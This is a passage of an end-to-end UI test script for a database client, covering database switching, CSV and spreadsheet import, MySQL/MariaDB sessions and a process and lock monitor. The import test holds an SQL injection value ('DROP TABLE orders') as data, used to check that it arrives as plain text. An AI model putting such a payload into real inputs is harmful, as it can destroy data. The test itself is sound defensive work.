    // Its schemas listed say the core opened its session and read them through it.
    await gisNode.locator(".row .label", { hasText: /^public$/ }).first().waitFor();
    assert.equal(sessionsOn("spelaion_gis"), before + 1, "one session for the expanded database");
    await shot("sdb-504-databases");
    await setTheme("dark", "dark");
    await shot("sdb-504-databases-dark");
    await setTheme("light", "light");

    // A choice is a round trip to the core (is a transaction open?) before the tab starts
    // connecting, and the picker keeps showing the tab's database until the new session is there:
    // right after `selectOption` the tab is still connected to the old one. So the change has ended
    // only when the picker shows the new database and is enabled again (the tab is no longer busy
    // with it), never when a status that was already there is found. The same wait says a tab
    // opened on a database is there and on it.
    const pickerShows = (name) => page.waitForFunction(({ name }) => {
      const select = document.querySelector('.tab-panel:not([hidden]) select[name="tab-database"]');
      return select !== null && !select.disabled && select.value === name;
    }, { name });

    // A query opened from its row is connected to that database. The panel on screen is the
    // new tab's only once the tab is there (SDB-586): until then it is the tab that was active.
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await gis.click({ button: "right" });
    await page.getByRole("menu", { name: "Database spelaion_gis" }).getByRole("menuitem", { name: "New query", exact: true }).click();
    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, tabsBefore);
    await pickerShows("spelaion_gis");
    const gisPanel = page.locator(".tab-panel:not([hidden])");
    // A run's row count shows when its result ends, a moment before the core says the run
    // ended; until then the tab is running (its tab shows the spinner, Run is Cancel) and the
    // next Run pressed is ignored, as on #553 and #570 (SDB-531). The status line also keeps the
    // last run's count until the next one ends, so each query here returns a count of its own
    // (1, 2, 3 rows): its count shows that run ended its result, and the spinner going away that
    // the core ended the run, before the next action.
    const ran = async (rows) => {
      await gisPanel.locator(ROWS, { hasText: new RegExp(`(^|[^0-9])${rows} rows?\\b`) }).waitFor();
      await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
    };
    await gisPanel.locator(".status-connected").waitFor();
    await gisPanel.locator(".cm-content").click();
    await page.keyboard.insertText("select current_database() where current_database() = 'spelaion_gis';");
    await run(gisPanel);
    await ran(1);

    // SDB-505: the tab's database picker. Choosing another is a disconnect and a connect, never
    // a switch: back to the connection's own database, then to spelaion_gis again.
    const picker = gisPanel.locator('select[name="tab-database"]');
    await pickerShows("spelaion_gis");
    await shot("sdb-505-database-picker");
    await picker.selectOption("spelaion");
    await pickerShows("spelaion");
    await gisPanel.locator(".status-connected").waitFor();
    await replaceQuery(gisPanel, "select current_database() from generate_series(1, 2) where current_database() = 'spelaion';");
    await run(gisPanel);
    await ran(2);
    // With a transaction open, choosing another database asks first; Cancel keeps the session.
    await replaceQuery(gisPanel, "begin;");
    await run(gisPanel);
    await gisPanel.locator(".tx-badge").waitFor();
    await page.locator(".tabbar .tab.active .tab-running").waitFor({ state: "detached" });
    await picker.selectOption("spelaion_gis");
    const changeOpen = page.getByRole("dialog", { name: "Disconnect with an open transaction?" });
    await changeOpen.getByRole("button", { name: "Cancel", exact: true }).click();
    await changeOpen.waitFor({ state: "detached" });
    await gisPanel.locator(".tx-badge").waitFor();
    // Cancel ends the choice: the picker is enabled again on the database the tab kept.
    await pickerShows("spelaion");
    await picker.selectOption("spelaion_gis");
    await changeOpen.getByRole("button", { name: "Disconnect and roll back", exact: true }).click();
    await changeOpen.waitFor({ state: "detached" });
    await gisPanel.locator(".tx-badge").waitFor({ state: "detached" });
    await pickerShows("spelaion_gis");
    await gisPanel.locator(".status-connected").waitFor();
    // A tab whose session ended connects again to its database, as a restored tab does when it
    // runs: never quietly to the connection's own.
    await replaceQuery(gisPanel, "select pg_terminate_backend(pg_backend_pid());");
    await run(gisPanel);
    await gisPanel.locator(".status-lost").getByRole("button", { name: "Reconnect" }).click();
    await page.getByRole("dialog").getByText("Password for PG all databases").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    await gisPanel.locator(".status-connected").waitFor();
    await replaceQuery(gisPanel, "select current_database() from generate_series(1, 3) where current_database() = 'spelaion_gis';");
    await run(gisPanel);
    await ran(3);
    // Closed before the next tabs are counted: a close takes a moment to leave the tab bar.
    const closeActiveTab = async () => {
      const count = await page.locator(".tabbar .tab").count();
      await page.locator(".tabbar .tab.active .close").click();
      await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n - 1, count);
    };
    await closeActiveTab();

    // SDB-636: a new query on the connection opens on the last database chosen in a picker
    // (spelaion_gis, above), not on its own; choosing its own again forgets it, so a new query
    // after that opens on its own, as before.
    const ownRow = databaseRow("spelaion \\(its own\\)");
    const newQueryOnOwn = async () => {
      const count = await page.locator(".tabbar .tab").count();
      await ownRow.click({ button: "right" });
      await page.getByRole("menu").getByRole("menuitem", { name: "New query", exact: true }).click();
      await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n + 1, count);
    };
    await newQueryOnOwn();
    await pickerShows("spelaion_gis");
    const lastPanel = page.locator(".tab-panel:not([hidden])");
    await lastPanel.locator(".status-connected").waitFor();
    await shot("sdb-636-last-database");
    await lastPanel.locator('select[name="tab-database"]').selectOption("spelaion");
    await pickerShows("spelaion");
    await closeActiveTab();
    await newQueryOnOwn();
    await pickerShows("spelaion");
    await closeActiveTab();

    // SDB-506: backup and restore from a database's row act on that database, and say so.
    await gis.click({ button: "right" });
    await page.getByRole("menu", { name: "Database spelaion_gis" }).getByRole("menuitem", { name: "Back up…", exact: true }).click();
    const gisBackup = page.getByRole("dialog", { name: "Back up PG all databases · spelaion_gis" });
    await gisBackup.waitFor();
    await shot("sdb-506-backup-database");
    await gisBackup.getByRole("button", { name: "Close", exact: true }).click();
    await gisBackup.waitFor({ state: "detached" });
    await gis.click({ button: "right" });
    await page.getByRole("menu", { name: "Database spelaion_gis" }).getByRole("menuitem", { name: "Restore…", exact: true }).click();
    const gisRestore = page.getByRole("dialog", { name: "Restore into PG all databases · spelaion_gis" });
    await gisRestore.waitFor();
    await gisRestore.getByRole("button", { name: "Close", exact: true }).click();
    await gisRestore.waitFor({ state: "detached" });

    // Disconnecting from its row closes its session; deleting the connection closes the rest.
    await gis.click({ button: "right" });
    await page.getByRole("menu", { name: "Database spelaion_gis" }).getByRole("menuitem", { name: "Disconnect", exact: true }).click();
    await gisNode.locator(".row .label", { hasText: /^public$/ }).first().waitFor({ state: "detached" });
    await (await connectionMenu("PG all databases")).getByRole("menuitem", { name: "Delete…" }).click();
    const deleteAll = page.getByRole("dialog", { name: "Delete connection?" });
    await deleteAll.getByRole("button", { name: "Delete connection", exact: true }).click();
    await deleteAll.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG all databases" }).waitFor({ state: "detached" });
  }

  // Needs (e2e/steps.mjs): into Shop's schema main, which the explorer step expanded.
  step("import: a CSV into a new table, with its preview, columns and SQL shown first", { needs: ["explorer: view rows and generate SQL written by the core"] });
  {
    // ADR-038. A value made of quotes and SQL must arrive as plain text.
    const csvPath = join(userDir, "smoke-import.csv");
    const tricky = `Robert'); DROP TABLE orders; -- "quoted"`;
    writeFileSync(
      csvPath,
      [
        "id,name,amount,day,note",
        "1,plain,10.50,2024-01-31,x",
        `2,"${tricky.replaceAll('"', '""')}",3,2024-02-29,`,
        `3,"two\nlines",7.25,2024-03-01,y`,
        "",
      ].join("\r\n"),
    );
    const mainSchema = page.getByRole("button", { name: "Expand or collapse schema main" });
    await mainSchema.waitFor();
    await mainSchema.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Import data into a new table…" }).click();
    const dialog = page.getByRole("dialog", { name: "Import data" });
    await dialog.waitFor();
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, csvPath);
    await dialog.getByRole("button", { name: "Choose file…" }).click();
    const preview = dialog.getByRole("region", { name: "Preview" });
    await preview.locator("tbody tr").nth(2).waitFor();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    // The core's types: integer, decimal and date; mixed or missing values are text.
    assert.deepEqual(await preview.locator("th .import-kind").allTextContents(), ["Integer", "Text", "Decimal", "Date", "Text"]);
    await dialog.getByText("Types detected from 3 rows.").waitFor();
    // The note column is left out.
    await preview.getByRole("button", { name: "Leave out note" }).click();
    await preview.getByRole("button", { name: "Import note again" }).waitFor();
    await shot("sdb-10-preview");
    await dialog.getByRole("button", { name: "Next", exact: true }).click();
    assert.equal(await dialog.locator('input[name="import-table"]').inputValue(), "smoke_import");
    const mapping = dialog.getByRole("region", { name: "Columns" });
    assert.equal(await mapping.locator("tbody tr").count(), 4);
    assert.equal(await mapping.getByRole("textbox", { name: "Type of the column for amount" }).inputValue(), "NUMERIC");
    await shot("sdb-10-mapping");
    await dialog.getByRole("button", { name: "Review SQL…" }).click();
    const sql = dialog.locator(".import-sql");
    await sql.waitFor();
    const text = await sql.innerText();
    // SQLite's quoting leaves plain names as they are.
    assert.ok(text.startsWith("CREATE TABLE smoke_import (\n  id INTEGER,\n  name TEXT,\n  amount NUMERIC,\n  day DATE\n)"), text);
    assert.ok(text.endsWith("INSERT INTO smoke_import (id, name, amount, day) VALUES (?, ?, ?, ?)"), text);
    await shot("sdb-10-review");
    await dialog.getByRole("button", { name: "Import", exact: true }).click();
    await dialog.getByText(/^Imported 3 rows into smoke_import in /).waitFor();
    await shot("sdb-10-done");
    await dialog.getByRole("button", { name: "Open table" }).click();
    await dialog.waitFor({ state: "detached" });
    await page.locator(".tabbar .tab.active", { hasText: "smoke_import" }).waitFor();
    await page.locator(`.tab-panel:not([hidden]) ${ROWS}`, { hasText: "3 rows" }).waitFor();
    await page.keyboard.press("Control+w");
    await page.locator(".tabbar .tab.active", { hasText: "smoke_import" }).waitFor({ state: "detached" });

    // The tricky value arrived as text; then the table goes again.
    const check = await newQuery("Shop (SQLite)", `select id from smoke_import where name = '${tricky.replaceAll("'", "''")}' and amount = 3;`);
    await run(check);
    await check.locator(ROWS, { hasText: "1 row" }).waitFor();
    await replaceQuery(check, "drop table smoke_import;");
    await run(check);
    const dropImported = page.getByRole("dialog", { name: "Run these statements?" });
    await dropImported.getByRole("button", { name: "Run anyway" }).click();
    await dropImported.waitFor({ state: "detached" });
    await check.getByText("Statement 1: OK", { exact: false }).first().waitFor();
    await page.locator(".tabbar .tab.active .close").click();

    // The workbook exported above: its sheets are offered, and the chosen one is read (SDB-390).
    const workbookDir = join(userDir, "xlsx");
    const workbook = join(workbookDir, readdirSync(workbookDir)[0]);
    await mainSchema.click({ button: "right" });
    await page.getByRole("menuitem", { name: "Import data into a new table…" }).click();
    const sheets = page.getByRole("dialog", { name: "Import data" });
    await sheets.waitFor();
    await page.evaluate((path) => { window.__spelaionOpenPath = path; }, workbook);
    await sheets.getByRole("button", { name: "Choose file…" }).click();
    const sheetPreview = sheets.getByRole("region", { name: "Preview" });
    await sheetPreview.locator("tbody tr").first().waitFor();
    await page.evaluate(() => { delete window.__spelaionOpenPath; });
    await sheets.locator(".import-options summary").click();
    const sheetSelect = sheets.locator('select[name="import-sheet"]');
    // A sheet per table, in the order they were chosen; the first one is read.
    assert.deepEqual(await sheetSelect.locator("option").allTextContents(), ["orders", "customer"]);
    await sheetPreview.locator("th", { hasText: "customer_id" }).waitFor();
    await sheets.getByText("Types detected from the first 1,000 rows", { exact: false }).waitFor();
    await shot("sdb-390-import-sheet");
    await sheetSelect.selectOption("customer");
    await sheetPreview.locator("th", { hasText: "customer_id" }).waitFor({ state: "detached" });
    await sheets.getByRole("button", { name: "Close", exact: true }).click();
    await sheets.waitFor({ state: "detached" });
  }

  step("MySQL and MariaDB: password, TLS, types and the schema explorer");
  // Only an encrypted session has a cipher: the row exists only if TLS is on.
  for (const [connection, version, status] of [
    ["MySQL (Docker)", /8\.4\./, "performance_schema.session_status"],
    ["MariaDB (Docker)", /MariaDB/, "information_schema.session_status"],
  ]) {
    panel = await newQuery(
      connection,
      `select 42 as answer, 'text ñ €' as txt, cast('2026-01-31' as date) as day, variable_value as cipher
from ${status}
where variable_name = 'Ssl_cipher' and variable_value <> '';`,
    );
    await panel.getByRole("button", { name: "Connect to choose database" }).click();
    await page.getByRole("dialog").getByText(`Password for ${connection}`).waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    const database = panel.getByLabel("Database", { exact: true });
    await database.locator('option[value="information_schema"]').waitFor({ state: "attached" });
    await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await database.elementHandle());
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    assert.match(await panel.locator(".status-connected").innerText(), version);
    if (connection.startsWith("MySQL")) await shot("07b-mysql");
    await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await database.elementHandle());
    await database.selectOption("information_schema");
    await page.waitForFunction((el) => !el.disabled && el.value === "information_schema", await database.elementHandle());
    await replaceQuery(panel, "select 1 where database() = 'information_schema';");
    let previousResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await run(panel);
    await page.waitForFunction((el) => !el.isConnected, previousResult);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await page.waitForFunction((el) => !el.disabled, await database.elementHandle());
    await replaceQuery(panel, "use spelaion; select 1 where database() = 'spelaion';");
    previousResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
    await run(panel);
    await page.waitForFunction((el) => !el.isConnected, previousResult);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await database.elementHandle());
  }
  // Needs (e2e/steps.mjs): starts from the tab the MySQL and MariaDB step left.
  step("a grid read on one connection is read-only once the tab moves to another, and nothing is written there", { needs: ["MySQL and MariaDB: password, TLS, types and the schema explorer"] });
  {
    const shown = page.locator(".tab-panel:not([hidden])");
    const activeTab = page.locator(".tabbar .tab.active");
    const keptTab = await activeTab.locator(".tab-label").innerText();
    const asked = (connection) => page.getByRole("dialog").getByText(`Password for ${connection}`);
    const logIn = async (connection) => {
      await asked(connection).waitFor();
      await page.getByLabel("Password", { exact: true }).fill("spelaion");
      await page.getByRole("button", { name: "Connect", exact: true }).click();
      await asked(connection).waitFor({ state: "detached" });
    };
    // The same table and key on both servers, with different names in row 1.
    for (const [connection, value] of [["MariaDB (Docker)", "mariadb"], ["MySQL (Docker)", "mysql"]]) {
      await newQuery(connection, `create table if not exists spelaion.sdb137 (id int primary key, name varchar(20)); delete from spelaion.sdb137 where id = 1; insert into spelaion.sdb137 values (1, '${value}');`);
      await run(shown);
      await logIn(connection);
      await shown.getByText("Statement 3: 1 row", { exact: false }).waitFor();
      if (connection === "MariaDB (Docker)") await activeTab.locator(".close").click();
    }
    const readTab = await activeTab.locator(".tab-label").innerText();
    await replaceQuery(shown, "select id, name from spelaion.sdb137;");
    await run(shown);
    await shown.getByRole("button", { name: "Add row" }).and(shown.locator(":enabled")).waitFor();
    // The tab moves to MariaDB. Run asks for a value after connecting there; cancelled, the
    // rows read on MySQL stay on screen with the tab connected to MariaDB.
    const connectionList = shown.locator(".toolbar select").first();
    const mariadb = await connectionList.locator("option", { hasText: "MariaDB (Docker) (" }).first().getAttribute("value");
    await connectionList.selectOption(mariadb);
    // Without a session to ask, no row edit bar is drawn (ADR-099, point 8).
    await shown.getByRole("button", { name: "Add row" }).waitFor({ state: "detached" });
    await replaceQuery(shown, "select :marker;");
    await run(shown);
    await logIn("MariaDB (Docker)");
    const values = page.getByRole("dialog", { name: "Query parameters" });
    await values.waitFor();
    await values.getByRole("button", { name: "Cancel", exact: true }).click();
    await values.waitFor({ state: "detached" });
    await activeTab.locator(".dot-connected").waitFor();
    // The editability check runs again on MariaDB's session: the core says no, and why.
    await shown.locator(".result-read-only", { hasText: "Read-only: the rows were read on another connection or database: run the query again" }).waitFor();
    assert.equal(await shown.getByRole("button", { name: "Add row" }).count(), 0, "the grid stays read-only, with no edit bar");
    const box = await shown.locator(".grid-scroller").boundingBox();
    await page.mouse.dblclick(box.x + 52 + 110 + 20, box.y + 34 + 12);
    await twoFrames();
    assert.equal(await shown.locator("input.cell-editor").count(), 0, "a cell of the old rows cannot be edited");
    await shot("12a3-connection-changed-read-only-light");
    await darkShot("12a3-connection-changed-read-only-dark");
    // Nothing was written on either server.
    // Two rows only if row 1 still has MariaDB's name (the grid on screen has one row).
    await replaceQuery(shown, "select n from (select 1 as n union all select 2) v where exists (select 1 from spelaion.sdb137 where id = 1 and name = 'mariadb');");
    await run(shown);
    await shown.locator(ROWS, { hasText: "2 rows" }).waitFor();
    await activeTab.locator(".close").click();
    await page.locator(".tabbar .tab", { hasText: readTab }).waitFor({ state: "detached" });
    await page.locator(".tabbar .tab .tab-label", { hasText: keptTab }).first().click();
    await page.locator(".tabbar .tab.active", { hasText: keptTab }).waitFor();
    const mysqlCheck = await newQuery("MySQL (Docker)", "select n from (select 1 as n union all select 2) v where exists (select 1 from spelaion.sdb137 where id = 1 and name = 'mysql');");
    await run(mysqlCheck);
    await logIn("MySQL (Docker)");
    await mysqlCheck.locator(ROWS, { hasText: "2 rows" }).waitFor();
    await activeTab.locator(".close").click();
    await page.locator(".tabbar .tab .tab-label", { hasText: keptTab }).first().click();
    await page.locator(".tabbar .tab.active", { hasText: keptTab }).waitFor();
  }
  // Needs (e2e/steps.mjs): reads the active tab's SQL; the MySQL and PostgreSQL passwords are typed in earlier steps.
  step("process monitor: independent connection, filtering and SQL details", { needs: ["SQLite: aggregation", "direct PostgreSQL", "MySQL and MariaDB: password"] });
  const currentSqlBeforeMonitor = await panel.locator(".cm-content").innerText();
  await activities.getByRole("button", { name: "Processes", exact: true }).click();
  const processSidebar = page.locator("#processes-sidebar");
  assert.ok(await processSidebar.getByRole("button", { name: /Shop \(SQLite\)/ }).isDisabled());
  await processSidebar.getByRole("button", { name: "MySQL (Docker)", exact: true }).click();
  const monitor = page.getByRole("region", { name: "Processes", exact: true });
  await monitor.locator(".process-table tbody tr").first().waitFor();
  assert.ok(await monitor.locator(".process-table tbody tr").count() >= 1);
  await monitor.locator(".process-table tbody tr:has(.process-own)").click();
  await monitor.getByText("This is the monitoring connection.", { exact: true }).waitFor();
  assert.ok(await monitor.getByRole("button", { name: "End connection" }).isDisabled());
  assert.ok(await monitor.getByRole("button", { name: "Cancel query" }).isDisabled());
  // The process-control command accepts the structured target and must reject calls that
  // have not passed the confirmation step. This uses an isolated test session.
  const unconfirmedError = await page.evaluate(async () => {
    const invoke = window.__TAURI_INTERNALS__.invoke;
    const connection = (await invoke("list_connections")).find((item) => item.name === "MySQL (Docker)");
    const session = "e2e-process-confirmation";
    try {
      // A connection is named by its folder and its id (ADR-075), as the page names it.
      const key = { folder: connection.folder ?? null, id: connection.id };
      const outcome = await invoke("connect", { session, connection: key, password: "spelaion", remember: false, editor: false });
      if (outcome.kind !== "connected") throw new Error(`unexpected connection outcome: ${outcome.kind}`);
      const snapshot = await invoke("list_processes", { session });
      const row = snapshot.processes.find((item) => item.id === snapshot.ownId);
      const target = { id: row.id, user: row.user, host: row.host, command: row.command, sql: row.sql, identity: row.identity };
      try {
        await invoke("control_process", { session, target, terminate: true, confirmed: false });
        return "no error";
      } catch (error) { return String(error); }
    } finally {
      await invoke("disconnect", { session });
    }
  });
  assert.match(unconfirmedError, /confirmation is required/);
  await monitor.getByLabel("Search processes…").fill("no-such-process-marker");
  await monitor.getByText("No processes match these filters.").waitFor();
  await monitor.getByLabel("Search processes…").fill("");
  await monitor.getByLabel("Database", { exact: true }).selectOption({ label: "No database" });
  await monitor.getByLabel("Database", { exact: true }).selectOption("");
  await monitor.getByLabel("Auto refresh").selectOption("5");
  await monitor.getByLabel("Auto refresh").selectOption("0");
  await monitor.getByRole("button", { name: "Refresh", exact: true }).click();
  await monitor.locator(".process-table tbody tr").first().waitFor();
  // One plain object panel (ADR-100, point 2): the object bar (the connection, the view, its
  // tools at the right), the filter bar, the list with its details and the status line.
  await assertPlainObjectPanel(monitor, { connection: "MySQL (Docker)", last: "process-footer" });
  await monitor.getByRole("toolbar", { name: "Process monitor tools", exact: true }).getByRole("button", { name: "Refresh", exact: true }).waitFor();
  await shot("07b-process-monitor");
  await processSidebar.getByRole("button", { name: "MariaDB (Docker)", exact: true }).click();
  await monitor.locator(".object-bar .object-connection", { hasText: "MariaDB (Docker)" }).waitFor();
  await monitor.locator(".process-table tbody tr:has(.process-own)").waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0, "the monitor reuses the connected tab's credentials");
  await processSidebar.getByRole("button", { name: "Postgres (Docker)", exact: true }).click();
  await monitor.locator(".object-bar .object-connection", { hasText: "Postgres (Docker)" }).waitFor();
  await monitor.locator(".process-table tbody tr:has(.process-own)").click();
  await monitor.getByText("PostgreSQL may truncate the SQL it reports.").waitFor();
  assert.ok(await monitor.getByRole("button", { name: "End connection" }).isDisabled());
  await monitor.getByLabel("State", { exact: true }).selectOption("idle");
  await monitor.locator(".process-table tbody tr").first().waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0, "PostgreSQL credentials are reused");
  // Needs (e2e/steps.mjs): in the monitor the step before opened.
  step("process monitor: locks, who blocks whom, and the server's settings", { needs: ["process monitor: independent connection"] });
  await monitor.getByLabel("State", { exact: true }).selectOption("all");
  // Two psql sessions in the PostgreSQL container: one holds a row lock, the other waits for it.
  const psql = (sql, ...flags) => ["compose", "-f", join(root, "testing/docker/compose.yaml"), "exec", "-T", "postgres", "psql", "-U", "spelaion", "-d", "spelaion", "-X", "-q", ...flags, "-c", sql];
  execFileSync("docker", psql("DROP TABLE IF EXISTS smoke_locks; CREATE TABLE smoke_locks (id int PRIMARY KEY, v int); INSERT INTO smoke_locks VALUES (1, 1);"), { stdio: "ignore" });
  const lockHolder = spawn("docker", psql("BEGIN; UPDATE smoke_locks SET v = 10 WHERE id = 1; SELECT pg_sleep(120); ROLLBACK;"), { stdio: "ignore" });
  // Start the waiter only once the holder has its lock (SDB-624): its UPDATE has run when the
  // table has a granted row-exclusive lock, which it keeps until its transaction ends.
  const holdsLock = () => execFileSync("docker", psql("SELECT count(*) FROM pg_locks l JOIN pg_class c ON c.oid = l.relation WHERE c.relname = 'smoke_locks' AND l.mode = 'RowExclusiveLock' AND l.granted", "-t", "-A"), { encoding: "utf8" }).trim() !== "0";
  for (let i = 0; i < 60 && !holdsLock(); i++) await page.waitForTimeout(250);
  assert.ok(holdsLock(), "the lock holder has its row lock");
  const lockWaiter = spawn("docker", psql("UPDATE smoke_locks SET v = 20 WHERE id = 1;"), { stdio: "ignore" });
  try {
    await monitor.getByRole("radio", { name: "Locks", exact: true }).click();
    const chains = monitor.getByRole("list", { name: "Who blocks whom" });
    const refreshMonitor = monitor.getByRole("button", { name: "Refresh", exact: true });
    // The waiter needs a moment to reach the lock: refresh until the pair shows.
    for (let i = 0; i < 30 && (await chains.count()) === 0; i++) {
      await page.waitForTimeout(500);
      await refreshMonitor.click();
    }
    const head = chains.locator("li").first();
    await head.getByText("Blocks 1 session", { exact: true }).waitFor();
    await chains.locator("li").nth(1).getByText(/^Waiting/).waitFor();
    const lockTable = monitor.locator(".process-table");
    await lockTable.locator("tbody tr", { hasText: "public.smoke_locks" }).first().waitFor();
    await lockTable.locator("tbody tr:has(.lock-status.waiting)").first().waitFor();
    await head.getByRole("button").click();
    const lockDetails = monitor.getByRole("complementary", { name: "Lock details" });
    await lockDetails.locator(".process-sql-detail", { hasText: "pg_sleep(120)" }).waitFor();
    // Ending the blocking session goes through the process monitor's checks and confirmation. The
    // button stays disabled while a refresh is loading, so wait for it to turn on rather than
    // reading it once.
    await lockDetails.locator("button:enabled", { hasText: "End connection" }).waitFor({ timeout: 15_000 })
      .catch(() => assert.fail("the blocking session can be ended from here"));
    await shot("07c-lock-view");
    await setTheme("dark", "dark");
    await head.getByText("Blocks 1 session", { exact: true }).waitFor();
    await shot("07c-lock-view-dark");
    await setTheme("light", "light");
    await lockTable.locator("tbody tr:has(.lock-status.waiting)").first().click();
    await lockDetails.getByText("Waiting for", { exact: true }).waitFor();
    await monitor.getByLabel("Show", { exact: true }).selectOption("waiting");
    assert.equal(await lockTable.locator("tbody tr:has(.lock-status.granted)").count(), 0, "only waiting locks");
    await monitor.getByLabel("Show", { exact: true }).selectOption("all");
    await monitor.getByLabel("Search locks…").fill("no-such-lock-marker");
    await monitor.getByText("No locks match these filters.").waitFor();
    await monitor.getByLabel("Search locks…").fill("");

    await monitor.getByRole("radio", { name: "Settings", exact: true }).click();
    const settingsTable = monitor.locator(".settings-table");
    await settingsTable.locator("tbody tr", { hasText: "max_connections" }).first().waitFor();
    await monitor.getByLabel("Search settings…").fill("shared_buffers");
    await settingsTable.locator("tbody tr").first().waitFor();
    await settingsTable.locator("tbody tr", { hasText: "shared_buffers" }).first().click();
    const settingDetails = monitor.getByRole("complementary", { name: "Setting details" });
    await settingDetails.locator(".process-sql-detail", { hasText: /^\d+[kMG]B$/ }).waitFor();
    await settingDetails.getByText(/shared memory buffers/i).waitFor();
    await monitor.getByLabel("Search settings…").fill("");
    await shot("07d-server-settings");
    await monitor.getByLabel("Search settings…").fill("no-such-setting-marker");
    await monitor.getByText("No settings match this search.").waitFor();
    await monitor.getByLabel("Search settings…").fill("");

    step("process monitor: the live dashboard samples while it is shown (SDB-192)");
    await monitor.getByRole("radio", { name: "Dashboard", exact: true }).click();
    await monitor.getByText("Sampling every 5 s while this view is shown").waitFor();
    // No Auto refresh or Refresh here: the core's sampler decides when to read.
    assert.equal(await monitor.getByLabel("Auto refresh").count(), 0, "the dashboard has no auto refresh of its own");
    const dashboard = monitor.locator(".dashboard");
    await dashboard.getByRole("heading", { name: "Sessions", exact: true }).waitFor({ timeout: 20_000 });
    // Some work on the server; a second sample has rates, so the transactions show a number.
    execFileSync("docker", psql("CREATE TABLE smoke_dashboard AS SELECT g FROM generate_series(1, 20000) g; DROP TABLE smoke_dashboard;"), { stdio: "ignore" });
    const transactionsChart = dashboard.locator(".dashboard-chart", { has: page.getByRole("heading", { name: "Transactions", exact: true }) });
    await transactionsChart.locator(".dashboard-value dd", { hasText: /\d/ }).waitFor({ timeout: 20_000 });
    // What the chart has is drawn: a rate's first value is a dot until the next sample joins it
    // in a line. Waited for as it is, never through a hover.
    await transactionsChart.locator("svg circle.chart-dot, svg path.chart-line[d^='M']").first().waitFor({ state: "attached", timeout: 20_000 });
    assert.equal(await dashboard.locator(".dashboard-chart").count(), 4, "sessions, transactions, reads and log writes");
    await dashboard.getByText(/^Waiting: active sessions waiting on a lock/).waitFor();
    await assertPlainObjectPanel(monitor, { connection: "Postgres (Docker)", last: "dashboard" });
    await shot("sdb-192-dashboard");
    await setTheme("dark", "dark");
    await dashboard.getByRole("heading", { name: "Log writes", exact: true }).waitFor();
    await shot("sdb-192-dashboard-dark");
    await setTheme("light", "light");
    // The keyboard moves between samples: Home shows the first one's time.
    const transactionsSvg = transactionsChart.locator("svg");
    await transactionsSvg.focus();
    await page.keyboard.press("Home");
    // A vertical guide has no width, so it never counts as visible: it is checked as present.
    await transactionsChart.locator(".chart-guide").waitFor({ state: "attached" });
    await page.keyboard.press("Escape");
    assert.equal(await transactionsChart.locator(".chart-guide").count(), 0, "Escape goes back to the latest sample");
    // Hidden, it pauses; shown again, it still has its samples.
    await monitor.getByRole("radio", { name: "Settings", exact: true }).click();
    await monitor.locator(".settings-table").waitFor();
    await monitor.getByRole("radio", { name: "Dashboard", exact: true }).click();
    await dashboard.getByRole("heading", { name: "Sessions", exact: true }).waitFor({ timeout: 2_000 });
    assert.equal(await dashboard.getByText("Taking the first sample…").count(), 0, "the samples were kept while hidden");
    await monitor.getByText("Sampling every 5 s while this view is shown").waitFor();
    // The views are the shared segmented control (SDB-605): from Dashboard, the left arrow
    // goes to Locks and Home to Processes, the focus following the choice.
    const monitorViews = monitor.getByRole("radiogroup", { name: "View", exact: true });
    assert.equal(await monitorViews.getAttribute("class"), "segment-control");
    await monitorViews.getByRole("radio", { name: "Dashboard", exact: true }).focus();
    await page.keyboard.press("ArrowLeft");
    assert.equal(await monitorViews.getByRole("radio", { name: "Locks", exact: true }).getAttribute("aria-checked"), "true");
    await page.keyboard.press("Home");
    const processesView = monitorViews.getByRole("radio", { name: "Processes", exact: true });
    assert.equal(await processesView.getAttribute("aria-checked"), "true");
    assert.equal(await processesView.evaluate((radio) => radio === document.activeElement), true);
    await monitor.locator(".process-table tbody tr:has(.process-own)").waitFor();
  } finally {
    lockHolder.kill();
    lockWaiter.kill();
    execFileSync("docker", psql("SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE query LIKE '%smoke_locks%' AND pid <> pg_backend_pid(); DROP TABLE IF EXISTS smoke_locks;"), { stdio: "ignore" });
  }
  await activities.getByRole("button", { name: "Connections", exact: true }).click();
  assert.equal(await panel.locator(".cm-content").innerText(), currentSqlBeforeMonitor);
  step("MySQL's SHOW FULL PROCESSLIST: column filters on its result");
  // SQLyog-style column filters on SHOW FULL PROCESSLIST (no WHERE possible there).
  panel = await newQuery("MySQL (Docker)", "show full processlist;");
  await run(panel);
  await page.getByRole("dialog").getByText("Password for MySQL (Docker)").waitFor();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await panel.locator(ROWS, { hasText: /\d+ rows?$/ }).waitFor();
  const processlistTotal = Number((await panel.locator(ROWS).innerText()).match(/(\d+) rows?/)[1]);
  // The filter bar moves the grid down: its box is read before every right-click.
  const rightClickFirstCell = async () => {
    const box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(box.x + 80, box.y + 34 + 12, { button: "right" });
  };
  const filterBy = async (op, value) => {
    await rightClickFirstCell();
    await openSubmenu(panel.getByRole("menuitem", { name: "Filter ▸" }));
    await panel.getByRole("menuitem", { name: "Custom filter…" }).click();
    const dialog = page.getByRole("dialog", { name: "Custom filter" });
